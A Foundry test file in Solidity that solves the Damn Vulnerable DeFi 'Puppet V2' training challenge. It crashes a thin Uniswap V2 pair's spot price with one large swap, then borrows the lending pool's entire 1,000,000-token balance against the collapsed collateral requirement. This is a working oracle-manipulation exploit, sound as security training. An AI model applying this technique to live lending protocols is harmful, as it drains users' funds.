// SPDX-License-Identifier: MIT
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {IUniswapV2Pair} from "@uniswap/v2-core/contracts/interfaces/IUniswapV2Pair.sol";
import {IUniswapV2Factory} from "@uniswap/v2-core/contracts/interfaces/IUniswapV2Factory.sol";
import {IUniswapV2Router02} from "@uniswap/v2-periphery/contracts/interfaces/IUniswapV2Router02.sol";
import {WETH} from "solmate/tokens/WETH.sol";
import {DamnValuableToken} from "dvd/DamnValuableToken.sol";
import {PuppetV2Pool} from "dvd/puppet-v2/PuppetV2Pool.sol";

// C-A: PuppetV2Pool spot-price oracle manipulation -> borrow all 1,000,000 DVT.
// Mirrors test/puppet-v2/PuppetV2.t.sol setUp (Uniswap V2 deployed via deployCode of
// the repo's prebuilt artifacts), then acts only as `player`.
contract CA_PuppetV2 is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address recovery = makeAddr("recovery");

    uint256 constant UNISWAP_INITIAL_TOKEN_RESERVE = 100e18;
    uint256 constant UNISWAP_INITIAL_WETH_RESERVE = 10e18;
    uint256 constant PLAYER_INITIAL_TOKEN_BALANCE = 10_000e18;
    uint256 constant PLAYER_INITIAL_ETH_BALANCE = 20e18;
    uint256 constant POOL_INITIAL_TOKEN_BALANCE = 1_000_000e18;

    WETH weth;
    DamnValuableToken token;
    IUniswapV2Factory uniswapV2Factory;
    IUniswapV2Router02 uniswapV2Router;
    IUniswapV2Pair uniswapV2Exchange;
    PuppetV2Pool lendingPool;

    function setUp() public {
        startHoax(deployer);
        vm.deal(player, PLAYER_INITIAL_ETH_BALANCE);

        token = new DamnValuableToken();
        weth = new WETH();

        uniswapV2Factory = IUniswapV2Factory(
            deployCode("../../src/builds/uniswap/UniswapV2Factory.json", abi.encode(address(0)))
        );
        uniswapV2Router = IUniswapV2Router02(
            deployCode(
                "../../src/builds/uniswap/UniswapV2Router02.json",
                abi.encode(address(uniswapV2Factory), address(weth))
            )
        );

        token.approve(address(uniswapV2Router), UNISWAP_INITIAL_TOKEN_RESERVE);
        uniswapV2Router.addLiquidityETH{value: UNISWAP_INITIAL_WETH_RESERVE}({
            token: address(token),
            amountTokenDesired: UNISWAP_INITIAL_TOKEN_RESERVE,
            amountTokenMin: 0,
            amountETHMin: 0,
            to: deployer,
            deadline: block.timestamp * 2
        });
        uniswapV2Exchange = IUniswapV2Pair(uniswapV2Factory.getPair(address(token), address(weth)));

        lendingPool =
            new PuppetV2Pool(address(weth), address(token), address(uniswapV2Exchange), address(uniswapV2Factory));

        token.transfer(player, PLAYER_INITIAL_TOKEN_BALANCE);
        token.transfer(address(lendingPool), POOL_INITIAL_TOKEN_BALANCE);

        vm.stopPrank();
    }

    function test_CA_puppetV2() public {
        // sanity: fair collateral before manipulation
        assertEq(lendingPool.calculateDepositOfWETHRequired(POOL_INITIAL_TOKEN_BALANCE), 300_000 ether);

        vm.startPrank(player, player);

        // 1) Dump all 10,000 DVT into the thin pair to crash the DVT price in WETH.
        address[] memory path = new address[](2);
        path[0] = address(token);
        path[1] = address(weth);
        token.approve(address(uniswapV2Router), PLAYER_INITIAL_TOKEN_BALANCE);
        uniswapV2Router.swapExactTokensForTokens({
            amountIn: PLAYER_INITIAL_TOKEN_BALANCE,
            amountOutMin: 0,
            path: path,
            to: player,
            deadline: block.timestamp * 2
        });

        uint256 wethFromSwap = weth.balanceOf(player);
        uint256 depositRequired = lendingPool.calculateDepositOfWETHRequired(POOL_INITIAL_TOKEN_BALANCE);
        console.log("WETH received from swap:        ", wethFromSwap);
        console.log("WETH collateral now required:   ", depositRequired);

        // 2) Wrap remaining 20 ETH, giving enough WETH to cover the collapsed collateral.
        weth.deposit{value: PLAYER_INITIAL_ETH_BALANCE}();
        uint256 totalWeth = weth.balanceOf(player);
        console.log("Total WETH held by player:      ", totalWeth);
        assertGe(totalWeth, depositRequired, "not enough WETH for manipulated collateral");

        // 3) Borrow the entire lending pool.
        weth.approve(address(lendingPool), type(uint256).max);
        lendingPool.borrow(POOL_INITIAL_TOKEN_BALANCE);

        // 4) Send loot to recovery.
        token.transfer(recovery, POOL_INITIAL_TOKEN_BALANCE);

        vm.stopPrank();

        // Impact
        assertEq(token.balanceOf(address(lendingPool)), 0, "Lending pool still has tokens");
        assertEq(token.balanceOf(recovery), POOL_INITIAL_TOKEN_BALANCE, "Not enough tokens in recovery");
        console.log("Lending pool DVT balance:       ", token.balanceOf(address(lendingPool)));
        console.log("Recovery DVT balance:           ", token.balanceOf(recovery));
    }
}
